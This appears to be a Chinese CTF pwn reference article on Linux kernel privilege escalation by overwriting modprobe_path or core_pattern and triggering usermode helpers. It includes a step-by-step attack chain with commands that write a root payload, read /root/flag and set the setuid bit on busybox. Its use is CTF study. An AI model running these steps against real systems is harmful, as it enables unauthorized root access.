---
title: "CTF Pwn - usermodehelper 与 workqueue：延迟执行窗口与提权收尾"
categories: ["pwn"]
topics:
  - "call_usermodehelper 的 argv/envp 与执行路径"
  - "modprobe_path / core_pattern 覆写的可用性判据"
  - "workqueue 延迟执行与竞态窗口"
  - "从任意写到 root 的命令执行链"
signals:
  - "内核版本 5.x/6.x 且 /proc/sys/kernel/modprobe 可写（或已知任意写原语）"
  - "目标加载未知二进制（execve 的 ENOEXEC）会触发 modprobe，或 /proc/sys/kernel/core_pattern 首字符不是 |"
  - "dmesg 出现 call_usermodehelper 相关栈，或 slabinfo 有 subprocess_info"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Pwn - usermodehelper 与 workqueue：延迟执行窗口与提权收尾

> **适用版本**：Linux 5.4–6.12（4.x 老内核的 khelper 线程模型差异单列说明）
> **最后更新**：2026-12-10
> **覆盖**：call_usermodehelper 执行路径、modprobe_path 与 core_pattern 覆写、workqueue 异步窗口、request_module 触发点、容器与 LSM 收尾限制
> **参考**：Linux 内核 usermode-helper 文档、kmod 文档、binfmt_misc 文档、proc(5) 的 sysctl 条目、Linux 内核 workqueue 文档

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

先回答三个问题：内核有没有 kmod 自动加载、目标有没有可写的静态路径、你的写原语是持久的还是瞬时的。

- 有 `CONFIG_MODULES=y` 且 `/proc/sys/kernel/modprobe` 非空，说明 kmod 自动加载还在，`modprobe_path` 路线成立，下一步取符号地址。
- 只有任意写（越界/UAF/页缓存写）而没有 sysctl 权限，路线仍在，但目标从 sysctl 变成 `.data` 里的字符数组，下一步确认写长度与结尾 NUL。
- 看到 `core_pattern` 首字符不是 `|` 且能写，说明 coredump 管道是第二条独立路线，下一步确认 `ulimit -c` 与 `core_pipe_limit`。
- 看到 `CONFIG_STATIC_USERMODEHELPER=y`，说明所有 helper 路径被钉死，下一步转纯 cred 覆写或 `modprobe.d` 配置路线。

信号逐条对应：

- **内核 5.x/6.x 且 modprobe 可写（或有任意写）**：说明 kmod 自动加载可用，下一步 `grep -w modprobe_path /proc/kallsyms` 拿地址。
- **目标会 execve 未知格式文件，或 core_pattern 首字符不是 `|`**：说明有现成触发面，下一步用 `\xff\xff\xff\xff` 文件或崩溃进程验证 `dmesg` 记录。
- **dmesg 出现 call_usermodehelper 栈**：说明近期有 helper 调用，下一步用 bpftrace 统计路径与频率，并确认是否被 LSM 拒绝。

## 核心知识点

### 1. 机制：call_usermodehelper 的三段式

`call_usermodehelper()` 是内核态执行用户态程序的唯一正规入口，调用方只提供路径、参数、环境和等待级别。

- `call_usermodehelper_setup(path, argv, envp, gfp_mask, init, cleanup, data)` 用 `kzalloc` 分配 `struct subprocess_info`，把路径、参数、环境和回调一起装进去。
- `argv` 是以 `NULL` 结尾的内核态 `char *[]`，`envp` 多为 `HOME=/`、`PATH=/sbin:/bin:/usr/sbin:/usr/bin` 这类静态数组；两者都必须是内核可直接访问的地址。
- 等待级别决定同步语义：`UMH_WAIT_PROC` 等到 helper 退出，`UMH_WAIT_EXEC` 只等到 `execve` 成功，`UMH_NO_WAIT` 立刻返回 0。
- 异步路径把 `info->work` 挂上 workqueue：4.x 早期是专用的 `khelper` 线程，现代内核换成 `system_unbound_wq`/`system_wq` 上的 kworker，helper 与调用者并发运行。
- worker 线程先切到 root 凭据（早年直接引用 `init_cred`，5.x 后期改成 `prepare_kernel_cred(NULL)` 后 `commit_creds`），因此 helper 一定是 uid 0。
- 真正的执行动作是 `kernel_execve(info->path, info->argv, info->envp)`，它在 worker 上下文里完成路径解析、权限检查与 binfmt 匹配。
- `subprocess_info` 里的 `path`/`argv` 只是指针，不是字符串副本；改掉它们指向的静态数组，已经排队的 helper 也会读到新值。
- 模块名、core 文件名这类动态参数由调用点用 `kstrdup`/`kmalloc` 复制，`cleanup` 回调负责释放；`UMH_NO_WAIT` 返回后调用者不能再动这些内存。
- `call_usermodehelper()` 是 setup 加 exec 的快捷封装，modprobe、coredump、uevent、poweroff 四条主流路径最终都落到它。
- `UMH_WAIT_PROC` 的完成信号来自 `umh_complete()`，`UMH_WAIT_EXEC` 用的是另一条 completion，分别在 helper 退出与 exec 成功时唤醒调用者。
- `init` 回调在 `commit_creds` 之前执行，可以修改即将安装的 cred 或做命名空间切换；`cleanup` 在 `subprocess_info` 释放前执行。
- 失败返回集中在 `-ENOMEM`、`-ENOENT`、`-EPERM`；`UMH_NO_WAIT` 下错误只体现在 worker 的 `do_exit()` 里，调用者看不到。
- 因为 helper 是独立内核线程，它没有控制终端，fd 0/1/2 通常是关闭的，payload 想留输出必须自己重定向。
- `CONFIG_STATIC_USERMODEHELPER` 会在 setup 阶段直接覆盖 `path`，把内核里所有 helper 钉到同一个固定程序上，这是整条路线最彻底的封堵。
- `modprobe_path` 之所以好用，是因为它同时是 `__request_module` 的 argv[0] 和 `kernel_execve` 的路径参数，改一处影响两处。
- 任何 helper 利用都要回答两个问题：路径字符串什么时候被读，以及你改的那块内存在那之前是否仍然有效。

结论：helper 的 root 身份与调用者无关，可控的只有"执行哪一个程序"和"什么时候读到这个路径"。

### 2. 触发点：四条可劫持路径

能触发 helper 不等于能利用，先分清每条路径的前置条件与所需权限。

- `modprobe_path` 的唯一读取点在 `__request_module()` 到 `call_modprobe()`，argv 固定为 `{modprobe_path, "-q", "--", module_name, NULL}`。
- `search_binary_handler()` 在所有已注册 binfmt 都返回 `-ENOEXEC` 后，先检查 `bprm->buf` 前 4 字节是否全为可打印字符，全可打印就直接失败、不请求模块。
- 只有通过这条可打印检查，内核才调用 `request_module("binfmt-%04x", *(ushort *)(bprm->buf + 2))`，模块名来自文件第 3、4 字节。
- 因此触发文件必须"存在 + 有 x 位 + 魔数不认识"；`\xff\xff\xff\xff` 是最省事的头，任何非可打印且不撞 ELF/脚本/misc 的字节都行。
- 常见错误：`execve` 一个不存在的路径只得到 `-ENOENT`，根本走不到 binfmt 匹配；权限不足则是 `-EACCES`。
- `#!` 开头会被 `binfmt_script` 接走，ELF 被 `binfmt_elf` 接走，两者都不会触发 modprobe。
- binfmt 路径的 `request_module` 用 `UMH_WAIT_PROC`，触发线程会阻塞到 modprobe 退出，这给了第二个线程抢写的窗口。
- `core_pattern` 首字符为 `|` 时，`do_coredump()` 把 `|` 之后的字符串按空格拆成 argv，交给 `call_usermodehelper(..., UMH_WAIT_EXEC)`。
- coredump 路线要同时满足：进程因信号崩溃、`RLIMIT_CORE` 允许、`CONFIG_COREDUMP=y`，setuid 进程还要 `fs.suid_dumpable` 放行。
- `core_pipe_limit` 决定有多少并发 coredump 可以等待管道程序，值为 0 时会丢弃部分 core，调试时先 `echo 1 > /proc/sys/kernel/core_pipe_limit`。
- `uevent_helper`：往 `/sys/kernel/uevent_helper` 写路径后，uevent 以 `add`/`remove` 作 argv[1] 调用 helper；新内核 `CONFIG_UEVENT_HELPER` 默认关闭并逐步移除。
- `poweroff_cmd`：`orderly_poweroff()` 用 `call_usermodehelper` 执行该字符串，长度上限 `POWEROFF_CMD_PATH_LEN`，是第三个可劫持的静态路径。
- `binfmt_misc` 注册与 `modprobe.d` 的 `install` 指令也能改执行路径，但都需要 root 或 `CAP_SYS_ADMIN`，不属于无权限触发面。
- `modprobe_path[0] == '\0'` 时 `__request_module` 直接返回，等于把自动加载关掉；判定路线前先看这个 sysctl 是否为空。
- `modules_disabled=1` 只拦 `init_module`/`finit_module`，不拦 `__request_module` 的 helper 调用，别把它当防线。
- 触发成功的证据是 `dmesg` 里的 `request_module` 或 `runaway loop modprobe` 记录，以及 kmalloc-256 活跃数的瞬时抬升。

一句话判据：能让内核对一个格式不认识的已存在文件发起 exec，就已经拿到了 helper 触发面，剩下只是写哪里的问题。

### 3. 写入路径：两个静态数组与任意写原语

`modprobe_path` 与 `core_pattern` 都是可写数据段里的定长字符数组，写入本身不难，难在拿到写原语。

- `modprobe_path` 是 `char modprobe_path[KMOD_PATH_LEN] = "/sbin/modprobe";`，`KMOD_PATH_LEN` 为 256，位于 `.data`，写入必须留结尾 `\0`。
- `core_pattern` 是 `static char core_pattern[CORENAME_MAX_SIZE]`，`CORENAME_MAX_SIZE` 为 128，同样在 `.data`，超过 127 字节会踩到相邻变量。
- 两个数组都在可写数据段，不需要改页表权限；这比改 `.rodata` 里的函数指针简单得多。
- 任意写原语大致三类：栈或堆越界写、UAF 重占（`msg_msg`、`pipe_buffer`、`sk_buff`）、内核复制长度错误（`copy_from_user` 系列）。
- Dirty Pipe 一类页缓存写（5.8 引入，5.16.11、5.15.25、5.10.102 修复）只能改文件的页缓存，改不了内核 `.data`，所以它适合直接改 `/sbin/modprobe` 或 `/etc/passwd`。
- `/dev/mem` 路线要求 `CONFIG_STRICT_DEVMEM=n` 且能算出物理地址，现代发行版默认封死，优先级最低。
- 地址来源：`/proc/kallsyms`（`kptr_restrict=0` 时可读全址）、泄露的 text 指针加 vmlinux 符号偏移、`/sys/kernel/notes` 一类旁路信息。
- KASLR 只随机化基址，不动段内偏移；拿到任意一个内核 text 指针，就能推出 `modprobe_path` 与 `core_pattern` 的运行时地址。
- 写短路径（`/tmp/x`、`/p`）能减少跨越 8 字节块与踩坏相邻变量的概率，也更容易一次写成功。
- 如果原语只能按 qword 对齐写，把路径切成 8 字节块依次写，最后一块带上 `\0`。
- 写 `core_pattern` 时第一个字节必须是 `|`，否则内核把它当普通 core 文件名，不会调用 helper。
- `modprobe_path` 全局唯一，改动会影响之后所有模块自动加载；触发一次后要么尽快恢复，要么接受后续 kmod 全部失败。
- `CONFIG_MODULES=n` 时 kmod 相关代码根本不编译，`modprobe_path` 符号不存在，写它没有任何意义；先 `grep -w modprobe_path /proc/kallsyms` 确认。
- `kptr_restrict=2` 下连 root 读 kallsyms 都可能拿到 0，此时改用 dmesg 泄露的地址或 `/proc/kcore`（需要 root）。
- 写完最好读回验证：sysctl 写用 `cat` 复核，内存写用一次 `copy_to_user` 或直接让 helper 的行为说话。
- 若内核开了 `CONFIG_SECURITY_DMESG_RESTRICT`，`dmesg` 普通用户不可读，改用 `/dev/kmsg` 或 `journalctl -k`。

结论：先确定写原语能写多长、带不带 NUL、是不是持久，再决定打 `modprobe_path` 还是 `core_pattern`。

### 4. 竞态：从入队到 kernel_execve 的窗口

这一节只解决一个问题：如果写原语是瞬时的，什么时候写才能让 worker 读到。

- 排队点是 `queue_work(system_unbound_wq, &info->work)`（老内核是 `khelper_wq`），worker 何时运行取决于 CPU 负载、worker pool 并发上限与抢占模型。
- `UMH_WAIT_PROC` 下触发线程阻塞在 completion 上，kworker 并行执行 `kernel_execve`；两者是真正并发，"调用返回后才开始"是错误直觉。
- 空载机器上从入队到 `kernel_execve` 通常是几十微秒；高负载、深调用栈或 `CONFIG_PREEMPT_NONE` 下可以拉长到毫秒级。
- 持久写原语（越界写静态数组、UAF 稳定重占）不需要抢窗口：先写、后触发，helper 必然读到新值。
- 瞬时写原语（UAF 临时重占、一闪而过的映射）必须让写在 worker 执行前生效，典型做法是"线程 A 触发并阻塞，线程 B 立刻写"。
- `UMH_NO_WAIT` 的触发点没有阻塞语义，窗口短到几乎不可抢，只能靠绑核自旋或改用阻塞型触发点。
- 量窗口：`bpftrace` 同时挂 `kprobe:call_usermodehelper_exec` 与 `kprobe:kernel_execve`，用 `nsecs` 求差，多跑几百次取分布。
- 在 `/sbin/modprobe` 上挂 inotify 只能看到"helper 已经打开了文件"，那已经是窗口末端，适合标定而不适合抢写。
- 拉长窗口：把 worker 挤到忙核、让触发线程长时间持有 CPU，或在同一核上制造调度延迟。
- 缩短风险的相反操作：把写线程与触发线程分到不同物理核，避免写线程等触发线程让出 CPU。
- `core_pattern` 管道用 `UMH_WAIT_EXEC`，只等到 execve 成功就返回，窗口比 modprobe 路径更短，抢写难度更高。
- 窗口里不要做读文件、打印、sleep 之类耗时操作，一次 `write()` 或一次内核复制就够。
- 触发线程若被信号打断（`UMH_KILLABLE` 相关路径），helper 可能提前退出，同步点要按"看到输出文件出现"来等，而不是固定 sleep。
- 判断 helper 是否跑完：轮询 `/tmp/x` 是否存在，比 `sleep 1` 快且可靠。
- 并发触发多个 helper 会被 `kmod_concurrent_max` 限流，窗口测量要在限流阈值以下做。
- 竞态不是必需项：CTF 里九成场景的写原语是持久的，别为了"看起来高级"硬造时序。

结论：先给写原语分类（持久/瞬时），再决定时序；绝大多数题目根本不需要竞态。

### 5. 变体：request_module 的别名与配置面

同一条 helper 路线有很多入口，差别在于触发权限、模块名格式与内核配置。

- `net-pf-%d`：`socket(AF_ALG /*38*/, SOCK_SEQPACKET, 0)` 触发 `request_module("net-pf-38")`，`AF_VSOCK`(40)、`AF_XDP`(44) 同理。
- `char-major-%d-%d`：打开主/次设备号未注册的字符设备节点，内核请求 `char-major-<major>-<minor>`。
- `block-major-%d-%d`：打开未注册的块设备节点触发对应的 `block-major-*` 请求。
- `fs-%s`：`mount("none", "/mnt", "no_such_fs", 0, NULL)` 触发 `request_module("fs-no_such_fs")`，需要 `CAP_SYS_ADMIN`。
- `binfmt-%04x`：`execve` 未知格式时由 `bprm->buf[2..3]` 组成模块名，是唯一不需要任何特权的稳定触发面。
- `crypto-%s`：算法查找失败时 cryptomgr 会请求 `crypto-<name>`，但多发生在工作队列深处，触发条件更苛刻，优先级低。
- `uevent_helper`：老内核上写 `/sys/kernel/uevent_helper` 后随便触发一个 uevent 即可执行，payload 要先判断 `$1` 是 `add` 还是 `remove`。
- `modprobe.d` 的 `install <module> <cmd>` 能把指定模块的加载替换成任意命令，前提是 `/etc/modprobe.d/` 可写。
- 只读 rootfs 或容器镜像里 `/etc/modprobe.d/` 不可写时，直接改 `modprobe_path` 是唯一选择。
- 容器内 `kernel.modprobe` 是全局 sysctl，普通容器 root 写入会 `EPERM`，此时只能走内存写原语。
- `CONFIG_STATIC_USERMODEHELPER=y` 让 setup 无视传入路径，`modprobe_path` 与 `core_pattern` 同时失效，只能转纯 cred 覆写。
- `binfmt_misc` 注册（`/proc/sys/fs/binfmt_misc/register`）把匹配魔数交给指定解释器，需要 root，属于"合法持久化"变体。
- 模块名受 `MODULE_NAME_LEN`（64）限制，别把长路径或整段命令塞进 `binfmt-*` 名字里。
- 连续触发会撞上 `kmod_concurrent_max` 限流并打印 throttling 提示，看到这行说明触发确实发生了。
- `request_module` 在 `modprobe_path[0] == '\0'` 时直接短路，某些加固内核会这样关掉自动加载。
- 同一 payload 要幂等：多次 `add`/`remove` 事件、多次 execve 触发都可能让它重复执行。

选触发面的顺序：`binfmt-*`（无权限）优先于 `net-pf-*`（无权限但依赖协议族），再往后是 `fs-*`/`char-major-*`（要特权）与老内核 `uevent_helper`。

### 6. 收尾与坑：root 之后的十分钟

helper 以 root 跑只是起点，能不能稳定拿到 flag、能不能不把目标搞崩，取决于收尾细节。

- helper 拿到的是完整 root 凭据（`init_cred` 语义），与触发进程的 uid、`dumpable`、文件权限都无关。
- LSM 仍会介入：SELinux 下 helper 处于 `kernel_t`，执行 `/tmp/x` 需要该域的 `execute` 权限，被拒时 `dmesg` 有 `avc: denied`。
- Lockdown 模式（`/sys/kernel/security/lockdown` 为 `confidentiality`/`integrity`）会拒绝执行未签名程序，先确认这个文件的值。
- 容器里 `/proc/sys/kernel/modprobe` 是全局 sysctl，只有 init 用户命名空间的 `CAP_SYS_ADMIN` 才能写，普通容器 root 拿到的是 `EPERM`。
- kworker 借用 init 的 `fs` 结构，路径解析发生在初始挂载命名空间，容器里写的 `/tmp/x` 实际落在宿主根文件系统的 `/tmp`。
- helper 没有控制终端、fd 0/1/2 关闭，payload 必须自己 `exec >> /tmp/x 2>&1`，否则外部看不到任何效果。
- 收尾优先级：helper 直接 `cat flag > /tmp/x` 好于 `cp` 敏感文件，好于 `chmod 4755 /bin/busybox`，好于改 `/etc/passwd`。
- `chmod 4755 /bin/sh` 在 `nosuid` 挂载点或 LSM 下会失效，部分 shell 还会主动丢弃 setuid 特权，能直接读 flag 就别绕这一圈。
- `no_new_privs` 与 seccomp 都是任务级状态，kworker 不继承，别把它们当成 helper 路线的障碍。
- 真正的障碍是 `CONFIG_STATIC_USERMODEHELPER`、Lockdown、SELinux 策略与容器 sysctl 权限，排查顺序按这四项来。
- `core_pattern` 管道同样以 root 运行，但 setuid 进程且 `fs.suid_dumpable=0` 时 `do_coredump` 会直接跳过，触发不到。
- 验证 helper 身份：payload 里写 `id > /tmp/who`，读回应为 `uid=0(root)`。
- 恢复现场：把 `modprobe_path` 写回 `/sbin/modprobe`，删除 `/tmp` 下的 payload 与触发文件，避免后续 kmod 全挂。
- payload 要幂等且不要删除触发文件，否则第二次触发会失败。
- 如果 helper 执行了但看不到输出，先查 payload 路径是否按宿主视角存在、是否可执行、解释器是否存在。
- 收尾后再跑一次正常的未知格式 execve，确认不会再触发 payload，说明恢复干净。

结论：helper 路线的终点不是拿到 root，而是拿到 root 之后还能把现场恢复成原样。

## 攻击链与解题流程

下面五步按"判配置、定地址、造 payload、触发、收尾"排列，每步都给出可回退的分支。

### Step 1：确认内核配置与当前 sysctl

**目的**：判断 helper 路线是否可用，排除 `CONFIG_MODULES=n` 与 `STATIC_USERMODEHELPER`。
**命令**：`zcat /proc/config.gz | egrep 'CONFIG_MODULES|CONFIG_STATIC_USERMODEHELPER|CONFIG_COREDUMP'; cat /proc/sys/kernel/modprobe; cat /proc/sys/kernel/core_pattern`
**失败分支**：配置不可读且 `CONFIG_MODULES=n` 时改走 `core_pattern`；`STATIC_USERMODEHELPER=y` 则整条路线作废，转 cred 覆写。

### Step 2：拿到 modprobe_path 的运行时地址

**目的**：把任意写对准 `char modprobe_path[256]`，而不是靠猜。
**命令**：`grep -w modprobe_path /proc/kallsyms; grep -w core_pattern /proc/kallsyms`
**失败分支**：kallsyms 全 0（`kptr_restrict` 收紧）时用泄露的 text 基址加 vmlinux 符号偏移，或改打 `core_pattern`。

### Step 3：准备 payload 与触发文件

**目的**：让 helper 执行的第一个动作就能拿到 flag 或 root shell。
**命令**：`printf '#!/bin/sh\nid > /tmp/who\ncat /root/flag > /tmp/x\nchmod 4755 /bin/busybox\n' > /tmp/p; chmod 755 /tmp/p; printf '\xff\xff\xff\xff' > /tmp/t; chmod 755 /tmp/t`
**失败分支**：`/tmp` 不可写或 noexec 时换 `/dev/shm`；解释器不存在时用静态编译的 ELF 代替 `#!/bin/sh` 脚本。

### Step 4：写入路径并触发

**目的**：把 `modprobe_path` 改成 `/tmp/p`，并让内核真的去 exec 它。
**命令**：`/tmp/exploit --write 0xffffffff8xxxxxxx /tmp/p && /tmp/t; sleep 1; cat /tmp/x; ls -l /bin/busybox`
**失败分支**：触发返回 ENOEXEC 但 helper 没跑，先看 `dmesg` 是否有 `request_module` 记录；若写后立刻崩溃，改成"触发线程阻塞、第二线程写"的顺序。

### Step 5：收尾、验证、清理

**目的**：确认 root 已拿到并恢复现场，避免二次触发或后续 kmod 全挂。
**命令**：`/bin/sh -p -c 'id; cat /root/flag'; echo /sbin/modprobe > /proc/sys/kernel/modprobe; rm -f /tmp/p /tmp/t`
**失败分支**：`chmod 4755` 被 LSM 拒绝时改为 helper 直接 `cp /root/flag /tmp/x`；路径写错导致 helper 失败时用 `dmesg` 的栈回溯排查。

## 常见变体与绕过

- **core_pattern 管道**：首字符 `|` 时 coredump 交给 helper，argv 由空格拆分；判据是 `cat /proc/sys/kernel/core_pattern` 的首字符与 `ulimit -c`。
- **uevent_helper**：老内核写 `/sys/kernel/uevent_helper` 后触发 uevent 即可执行；判据是 `CONFIG_UEVENT_HELPER=y` 且该文件存在。
- **poweroff_cmd**：`orderly_poweroff()` 用 helper 执行该字符串；判据是 `/sys/module/kernel/parameters/` 下能看到它且长度不超过上限。
- **AF_ALG / net-pf-38**：`socket(38, SOCK_SEQPACKET, 0)` 触发 `request_module("net-pf-38")`；判据是调用后 `dmesg` 出现 `request_module`。
- **未知文件系统**：`mount("none", "/mnt", "xfs2", 0, NULL)` 触发 `fs-xfs2`；判据是 mount 返回 ENODEV 且 `dmesg` 有请求记录。
- **char-major 探测**：`mknod /tmp/c c 240 0` 后打开，触发 `char-major-240-0`；判据是能创建设备节点（需要 `CAP_MKNOD`）。
- **STATIC_USERMODEHELPER 封路**：所有 helper 路径被固定；判据是配置项，对策是转纯 cred 覆写或改 `modprobe.d`。
- **页缓存改 modprobe**：Dirty Pipe 一类写可以直接改 `/sbin/modprobe` 的内容；判据是内核 5.8–5.16.11 且能只读打开目标文件。

## 工具与脚本模板

下面命令按"看配置、取地址、造触发、量窗口、收尾"的顺序排列，路径与符号名按目标现场替换。

    - `cat /proc/sys/kernel/modprobe`：确认当前 modprobe 路径，非空说明 kmod 自动加载开启。
    - `echo /tmp/p > /proc/sys/kernel/modprobe`：root 下的标准覆写，CTF 里常用来验证 helper 环境。
    - `printf '\xff\xff\xff\xff' > /tmp/t; chmod 755 /tmp/t; /tmp/t`：制造 ENOEXEC，触发 `binfmt-ffff`。
    - `dmesg -w`：实时看 `request_module`、`call_usermodehelper` 栈与 runaway loop 提示。
    - `grep -E ' (modprobe_path|core_pattern)$' /proc/kallsyms`：取符号地址，是否可见由 `kptr_restrict` 决定。
    - `bpftrace -e 'kprobe:call_usermodehelper_exec { @[comm] = count(); }'`：统计触发次数与调用者。
    - `bpftrace -e 'kprobe:kernel_execve { printf("%llu %s\n", nsecs, str(arg0)); }'`：量 worker 到 exec 的延迟。
    - `cat /proc/slabinfo | egrep 'kmalloc-256|kmalloc-128'`：观察 `subprocess_info` 所在 slab 的活跃数波动。
    - `chmod 4755 /bin/busybox; /bin/busybox sh -p -c id`：经典收尾，`-p` 保住 euid。
    - `unshare -Ur -m sh -c 'cat /proc/sys/kernel/modprobe'`：确认 user/mount 命名空间里 sysctl 是否仍可写。
    - `ulimit -c unlimited; echo '|/tmp/p' > /proc/sys/kernel/core_pattern`：验证 coredump 管道触发面。
    - `ls -l /sys/module/kernel/parameters/poweroff_cmd`：确认第三个可劫持路径是否存在且可写。

```c
/* 触发 binfmt 自动加载：文件存在、可执行、魔数不认识 */
int fd = open("/tmp/t", O_WRONLY | O_CREAT | O_TRUNC, 0755);
unsigned char hdr[4] = {0xff, 0xff, 0xff, 0xff};
write(fd, hdr, sizeof(hdr));
close(fd);
chmod("/tmp/t", 0755);
execl("/tmp/t", "/tmp/t", NULL);
/* 返回 -1 且 errno == ENOEXEC 时，内核已经 request_module 过了 */
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| execve 返回 ENOENT，helper 没触发 | 触发文件必须已存在且可执行，缺文件走不到 binfmt 匹配 | 先 `chmod +x` 并确认路径在宿主根上 |
| helper 跑了但没有任何输出 | fd 0/1/2 关闭且无控制终端 | payload 内显式 `exec >> /tmp/x 2>&1` |
| 改了 modprobe_path 却被重置 | 恢复太早，或写入的是只读映射/临时页 | 确认 helper 执行后再恢复，或干脆不恢复 |
| dmesg 里只有 runaway loop | 新 modprobe 指向的二进制本身又是坏格式 | 换成 `#!/bin/sh` 脚本或静态 ELF |
| slabinfo 里 grep 不到 subprocess_info | 它由 `kzalloc` 分配，落在 kmalloc-256，没有独立 cache | 观察 kmalloc-256 活跃数或用 bpftrace |
| 容器里写 /proc/sys/kernel/modprobe 失败 | 全局 sysctl，需要 init 用户命名空间的 `CAP_SYS_ADMIN` | 走内存写原语，或 privileged 加 host 命名空间 |

- 验证：`cat /proc/sys/kernel/modprobe` 应变成你的路径，且 `dmesg` 在同一秒出现 `request_module` 记录。
- 验证：payload 首行 `#!/bin/sh`、权限 755，且按宿主视角的绝对路径存在。
- 验证：触发后 `/tmp/x` 内容为 flag 或 `id` 输出，说明 helper 确实以 root 运行。
- 验证：`ls -l /bin/busybox` 出现 `rws` 位，`/bin/busybox sh -p -c id` 返回 uid=0。
- 验证：恢复后再次触发不再执行 payload，确认现场干净。

## 进阶方向

- 研究 `CONFIG_STATIC_USERMODEHELPER` 与其 input 子配置对 argv 透传的影响边界。
- 对比 4.x `khelper` 线程与现代 `system_unbound_wq` 的调度差异，量化窗口分布。
- 分析 `UMH_KILLABLE` 与 cgroup kill 语义，看在容器逃逸场景下能否被打断或利用。
- 研究 `core_pattern` 在 pid 命名空间里的 `%P`/`%p` 展开差异与 coredump 管道注入。
- 追踪 `modules_disabled`、`unprivileged_userns_clone` 等 sysctl 对触发面的实际影响。
- 结合 eBPF LSM 与 lockdown 模式，评估 helper 路线在新内核上的存活空间。
- 探索 `binfmt_misc` 与 `modprobe` 的交互：注册解释器后触发路径如何变化。
- 研究 `request_module` 限流与超时行为，构造不会被 throttling 打断的稳定触发序列。

## 参考来源

- Linux 内核文档：Usermode Helper API 与执行模型。
- kmod 文档：modprobe 行为与 `/etc/modprobe.d` 配置语义。
- binfmt_misc 文档：二进制格式注册与解释器分派。
- proc(5) 手册页：`/proc/sys/kernel` 下 modprobe、core_pattern、core_pipe_limit 条目。
- Linux 内核 workqueue 文档：`system_wq`、unbound worker pool 与并发管理。
- Linux 内核 coredump 文档：管道模式、`core_pipe_limit` 与 `suid_dumpable`。
